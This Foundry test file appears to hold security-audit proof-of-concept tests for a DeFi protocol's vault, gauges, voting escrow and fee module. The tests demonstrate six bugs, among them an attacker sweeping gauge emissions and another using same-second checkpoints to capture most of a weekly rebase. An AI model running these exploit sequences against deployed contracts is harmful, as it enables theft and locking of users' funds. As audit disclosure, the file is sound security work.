// SPDX-License-Identifier: MIT
pragma solidity 0.8.13;

import "forge-std/Test.sol";
import "./NexusBase.t.sol";
import {IVotingEscrow} from "../../contracts/interfaces/IVotingEscrow.sol";

interface IDynFeeX {
    function setCustomFee(address pool, uint24 fee) external;
    function setFeeCap(address pool, uint24 cap) external;
    function setScalingFactor(address pool, uint64 k) external;
    function getFee(address pool) external view returns (uint24);
    function MAX_BASE_FEE() external view returns (uint256);
}

interface IPoolFeeX {
    function fee() external view returns (uint24);
}

contract NexusPoC is NexusBase {
    function setUp() public override {
        super.setUp();
    }

    // ---------------------------------------------------------------------------------------------
    // N-01: GrowthHYBR.deposit mints shares AFTER the deposit was added to the veNFT, so
    //       shares = amount * supply / (assetsBefore + amount). Every depositor after the first is
    //       diluted and the value is silently transferred to the existing holders.
    // ---------------------------------------------------------------------------------------------
    function test_N01_gHYBR_depositMintsTooFewShares() external {
        uint256 A = 1_000e18;
        _fundHybr(alice, A);
        _fundHybr(bob, A);

        vm.startPrank(alice);
        hybr.approve(address(gHybr), A);
        gHybr.deposit(A, alice);
        vm.stopPrank();

        vm.startPrank(bob);
        hybr.approve(address(gHybr), A);
        gHybr.deposit(A, bob);
        vm.stopPrank();

        // both deposited the same amount, but bob only got half the shares
        assertEq(gHybr.balanceOf(alice), A, "alice shares");
        assertEq(gHybr.balanceOf(bob), A / 2, "bob shares (should be A)");
        assertEq(gHybr.totalAssets(), 2 * A);

        uint256 bobValue = gHybr.calculateAssets(gHybr.balanceOf(bob));
        uint256 aliceValue = gHybr.calculateAssets(gHybr.balanceOf(alice));
        emit log_named_decimal_uint("bob deposited", A, 18);
        emit log_named_decimal_uint("bob redeemable", bobValue, 18);
        emit log_named_decimal_uint("alice redeemable", aliceValue, 18);
        assertApproxEqAbs(bobValue, (2 * A) / 3, 1e6);
        assertApproxEqAbs(aliceValue, (4 * A) / 3, 1e6);

        // realize it: bob withdraws inside the withdraw window and gets a veNFT worth ~66% of his deposit (minus 1% fee)
        uint256 epochStart = (block.timestamp / WEEK) * WEEK;
        vm.warp(epochStart + gHybr.head_not_withdraw_time() + 1);
        vm.prank(bob);
        uint256 bobNft = gHybr.withdraw(A / 2);
        IVotingEscrow.LockedBalance memory l = _locked(bobNft);
        uint256 got = uint256(int256(l.amount));
        emit log_named_decimal_uint("bob veNFT amount after withdraw", got, 18);
        assertLt(got, (A * 67) / 100, "bob lost ~1/3 of his deposit");
        assertEq(votingEscrow.ownerOf(bobNft), bob);
    }

    function _locked(uint256 id) internal view returns (IVotingEscrow.LockedBalance memory l) {
        (int128 amount, uint256 end, bool perm) = votingEscrow.locked(id);
        l.amount = amount;
        l.end = end;
        l.isPermanent = perm;
    }

    // ---------------------------------------------------------------------------------------------
    // N-02: GaugeCL._claimFees uses balanceOf(token0/token1) instead of the amounts returned by
    //       pool.collectFees(). For any CL pool that contains HYBR (the reward token) the whole
    //       emission balance of the gauge is pushed to the internal bribe. Anyone can call it.
    // ---------------------------------------------------------------------------------------------
    function test_N02_GaugeCL_claimFeesSweepsEmissions() external {
        (address pool, GaugeCL gauge) = _createCLPoolAndGauge(address(hybr), address(tokX));
        uint256 lp = _mintPosition(alice, pool, 1_000e18);
        _stake(alice, gauge, lp);

        // vote for the pool inside the voting window of this epoch
        vm.warp((block.timestamp / WEEK) * WEEK + NO_VOTE + 1);
        _lockAndVote(bob, pool, 10_000e18);

        // new epoch: emissions are distributed to the gauge
        _toNextEpoch(10);
        gaugeManager.distributeAll();
        uint256 emissions = hybr.balanceOf(address(gauge));
        assertGt(emissions, 0, "gauge funded");

        // half an epoch later alice has accrued rewards
        vm.warp(block.timestamp + 900);
        vm.prank(alice);
        uint256 aliceEarned = gauge.earned(lp);
        assertGt(aliceEarned, 0);

        // anyone (or the routine GaugeManager.distributeFees()) calls claimFees
        address intBribe = gaugeManager.internal_bribes(address(gauge));
        uint256 epochStart = (block.timestamp / WEEK) * WEEK;
        vm.prank(attacker);
        gauge.claimFees();

        // all LP emissions were sent to the voters' internal bribe as if they were swap fees
        assertEq(hybr.balanceOf(address(gauge)), 0, "gauge emptied");
        assertGe(IBribeX(intBribe).tokenRewardsPerEpoch(address(hybr), epochStart), emissions, "emissions became fees");

        // alice cannot claim, and cannot even withdraw her staked LP NFT
        vm.prank(alice);
        vm.expectRevert();
        gauge.withdraw(lp, 1);
        assertEq(INFPMX(clNonfungiblePositionManager).ownerOf(lp), address(gauge), "LP NFT stuck in gauge");
    }

    // ---------------------------------------------------------------------------------------------
    // N-03: GaugeCL.notifyRewardAmount puts pool.rollover() into rewardReserve but computes
    //       rewardRate only from the new amount. The rolled-over emissions are never streamed and
    //       are wiped by the next syncReward(): permanently stuck in the gauge.
    // ---------------------------------------------------------------------------------------------
    function test_N03_GaugeCL_rolloverNeverDistributed() external {
        (address pool, GaugeCL gauge) = _createCLPoolAndGauge(address(tokX), address(tokY));
        uint256 lp = _mintPosition(alice, pool, 1_000e18);

        vm.warp((block.timestamp / WEEK) * WEEK + NO_VOTE + 1);
        _lockAndVote(bob, pool, 10_000e18);

        // epoch E1: emissions arrive while nobody is staked
        _toNextEpoch(10);
        gaugeManager.distributeAll();
        uint256 r1 = hybr.balanceOf(address(gauge));
        assertGt(r1, 0);

        // half of E1 passes with zero staked liquidity -> goes to rollover, then alice stakes
        vm.warp(block.timestamp + 895);
        _stake(alice, gauge, lp);
        uint256 rolled = ICLPoolX(pool).rollover();
        emit log_named_decimal_uint("rollover accrued in E1", rolled, 18);
        assertGt(rolled, r1 / 3);

        // epoch E2: notify. rollover is put in the reserve but not in the rate
        _toNextEpoch(10);
        uint256 balBefore = hybr.balanceOf(address(gauge));
        gaugeManager.distributeAll();
        uint256 r2 = hybr.balanceOf(address(gauge)) - balBefore;
        uint256 remaining = ((block.timestamp / WEEK) + 1) * WEEK - block.timestamp;
        assertEq(gauge.rewardRate(), r2 / remaining, "rate ignores rollover");
        assertEq(ICLPoolX(pool).rewardReserve(), r2 + rolled, "reserve includes rollover");

        // epoch E3: notify again. the old reserve (still holding the rollover) is overwritten
        _toNextEpoch(10);
        balBefore = hybr.balanceOf(address(gauge));
        gaugeManager.distributeAll();
        uint256 r3 = hybr.balanceOf(address(gauge)) - balBefore;
        assertEq(ICLPoolX(pool).rewardReserve(), r3, "E2 leftover wiped");

        // let E3 fully stream and claim everything alice (the only staker) can ever get
        _toNextEpoch(10);
        vm.prank(alice);
        gauge.withdraw(lp, 1); // claims all rewards (to veHYBR) and unstakes
        uint256 stuck = hybr.balanceOf(address(gauge));
        emit log_named_decimal_uint("HYBR stuck forever in gauge", stuck, 18);
        assertEq(ICLPoolX(pool).stakedLiquidity(), 0);
        // the stuck amount is essentially the E1 rollover (minus what dripped in the 10s gaps)
        assertGt(stuck, (rolled * 9) / 10);
    }

    // ---------------------------------------------------------------------------------------------
    // N-04: GaugeCL (Solidity 0.8.13) subtracts Uniswap-style "growth inside" accumulators with
    //       checked math. Those accumulators are designed to wrap (CLPool is 0.7.6, unchecked). When a
    //       position is staked while its rewardGrowthInside is "negative" (wrapped), the first time the
    //       real inside growth passes zero, _earned() underflows: getReward/earned/withdraw revert
    //       forever and the LP NFT is stuck in the gauge.
    // ---------------------------------------------------------------------------------------------
    uint160 internal constant SQRT_M1100 = 74988485323700416193056909252; // tick -1100
    uint160 internal constant SQRT_M100 = 78833030112140176575862854578; // tick -100
    uint160 internal constant SQRT_P600 = 81640896826356156310682304525; // tick 600

    function test_N04_GaugeCL_checkedGrowthInsideBricksPosition() external {
        (address pool, GaugeCL gauge) = _createCLPoolAndGauge(address(tokX), address(tokY));
        // a normal unstaked LP whose position initializes tick -1000
        _mintRange(carol, pool, 1_000e18, -1000, 2000);
        // a normal staked LP (so rewards accrue)
        uint256 lpA = _mintPosition(alice, pool, 1_000e18);
        _stake(alice, gauge, lpA);

        vm.warp((block.timestamp / WEEK) * WEEK + NO_VOTE + 1);
        _lockAndVote(bob, pool, 10_000e18);
        _toNextEpoch(10);
        gaugeManager.distributeAll(); // emissions start streaming

        // ordinary market activity: price dips below tick -1000 for a few seconds and comes back up to ~600
        vm.warp(block.timestamp + 100);
        _swapTo(pool, SQRT_M1100);
        vm.warp(block.timestamp + 10);
        _swapTo(pool, SQRT_P600);

        // victim mints [-1000, 400] (tick 400 is fresh, price above it) and stakes it
        address dave = address(0xDA7E);
        uint256 lpD = _mintRange(dave, pool, 1_000e18, -1000, 400);
        _stake(dave, gauge, lpD);
        uint256 snap = gauge.rewardGrowthInside(lpD);
        emit log_named_uint("growth-inside snapshot at stake (wrapped)", snap);
        assertGt(snap, type(uint256).max / 2, "snapshot is a wrapped (negative) accumulator");

        // price comes back into dave's range and rewards accrue normally
        vm.warp(block.timestamp + 10);
        _swapTo(pool, SQRT_M100);
        vm.warp(block.timestamp + 600);

        // dave can no longer read, claim, or withdraw: checked underflow in _earned()
        vm.prank(dave);
        vm.expectRevert(stdError.arithmeticError);
        gauge.earned(lpD);

        vm.prank(dave);
        vm.expectRevert(stdError.arithmeticError);
        gauge.withdraw(lpD, 1);

        uint256[] memory ids = new uint256[](1);
        ids[0] = lpD;
        vm.prank(dave);
        vm.expectRevert(stdError.arithmeticError);
        gaugeManager.claimRewards(address(gauge), ids, 1);

        // and it never recovers: growth inside only increases from here
        _toNextEpoch(10);
        gaugeManager.distributeAll();
        vm.warp(block.timestamp + 900);
        vm.prank(dave);
        vm.expectRevert(stdError.arithmeticError);
        gauge.withdraw(lpD, 1);
        assertEq(INFPMX(clNonfungiblePositionManager).ownerOf(lpD), address(gauge), "LP NFT stuck");

        // alice (whose snapshot was not wrapped) is unaffected
        vm.prank(alice);
        gauge.withdraw(lpA, 1);
    }

    // ---------------------------------------------------------------------------------------------
    // N-05: VotingEscrow._checkpoint appends a new global point for every checkpoint in the same
    //       second (no overwrite) and the exact-match binary search returns the FIRST point with that
    //       timestamp. totalSupplyAtT(t) then ignores locks created later in that same second, while
    //       balanceOfNFTAt(t) counts them. RewardsDistributor samples exactly t = weekEnd - 1, so a lock
    //       created in that second (after a cheap checkpoint()) is paid as if it were outside the supply.
    // ---------------------------------------------------------------------------------------------
    function test_N05_VE_sameSecondCheckpointsUnderstateSupply() external {
        // sync the distributor once (first mint) so the next rebase lands on the current week
        minter.update_period();
        uint256 W = (block.timestamp / WEEK) * WEEK;

        // honest veHYBR holder for the whole week
        uint256 amt = 50_000_000e18;
        _fundHybr(alice, amt);
        vm.startPrank(alice);
        hybr.approve(address(votingEscrow), amt);
        uint256 aliceId = votingEscrow.create_lock(amt, 2 * 365 days);
        vm.stopPrank();

        // attacker, in the very last second of the week: a few free global checkpoints, then his lock
        vm.warp(W + WEEK - 1);
        vm.roll(block.number + 1);
        _fundHybr(attacker, amt);
        vm.startPrank(attacker);
        votingEscrow.checkpoint();
        votingEscrow.checkpoint();
        votingEscrow.checkpoint();
        hybr.approve(address(votingEscrow), amt);
        uint256 attId = votingEscrow.create_lock(amt, 2 * 365 days);
        vm.stopPrank();

        uint256 t = W + WEEK - 1;
        uint256 supplyAt = votingEscrow.totalSupplyAtT(t);
        uint256 sumBal = votingEscrow.balanceOfNFTAt(aliceId, t) + votingEscrow.balanceOfNFTAt(attId, t);
        emit log_named_decimal_uint("totalSupplyAtT(weekEnd-1)", supplyAt, 18);
        emit log_named_decimal_uint("sum of balanceOfNFTAt(weekEnd-1)", sumBal, 18);
        assertLt(supplyAt, (sumBal * 6) / 10, "supply ignores the attacker's lock");

        // next week: rebase is minted and checkpointed
        vm.warp(W + WEEK + 1);
        vm.roll(block.number + 1);
        minter.update_period();
        uint256 weekTokens = rewardsDistributor.tokens_per_week(W);
        uint256 cA = rewardsDistributor.claimable(aliceId);
        uint256 cX = rewardsDistributor.claimable(attId);
        emit log_named_decimal_uint("rebase for the week", weekTokens, 18);
        emit log_named_decimal_uint("alice claimable", cA, 18);
        emit log_named_decimal_uint("attacker claimable (locked 1 second)", cX, 18);
        // the distributor promises far more than the week holds; the attacker gets ~100% instead of ~50%
        assertGt(cA + cX, (weekTokens * 15) / 10, "over-distribution");
        assertGt(cX, (weekTokens * 9) / 10);
    }

    // ---------------------------------------------------------------------------------------------
    // N-06: DynamicSwapFeeModule allows base fees / caps up to 50% ("launch anti-MEV protection"), but
    //       CLFactory.getSwapFee discards any module fee > 10% and silently falls back to the tick-spacing
    //       tier fee. A 30% launch fee becomes 0.3%; a volatility spike that pushes the dynamic fee above
    //       10% makes the fee collapse to the base tier exactly when it should be highest.
    // ---------------------------------------------------------------------------------------------
    function test_N06_feeAbove10pctSilentlyFallsBackToTier() external {
        address pool = ICLFactoryX(clPoolFactory).createPool(address(tokX), address(tokY), 200, uint160(1 << 96));
        IDynFeeX m = IDynFeeX(clSwapFeeModule);
        assertEq(m.MAX_BASE_FEE(), 500_000);
        vm.startPrank(feeManager);
        m.setCustomFee(pool, 300_000); // 30% launch fee, within the module's documented bounds
        m.setFeeCap(pool, 500_000);
        m.setScalingFactor(pool, 1);
        vm.stopPrank();

        assertEq(m.getFee(pool), 300_000, "module computes 30%");
        uint24 applied = IPoolFeeX(pool).fee();
        emit log_named_uint("fee actually charged by the pool (pips)", applied);
        assertEq(applied, 3_000, "pool charges the 0.3% tier fee instead");

        // same pool at 9%: honoured. The protection only disappears above 10%.
        vm.prank(feeManager);
        m.setCustomFee(pool, 90_000);
        assertEq(IPoolFeeX(pool).fee(), 90_000);
    }
}
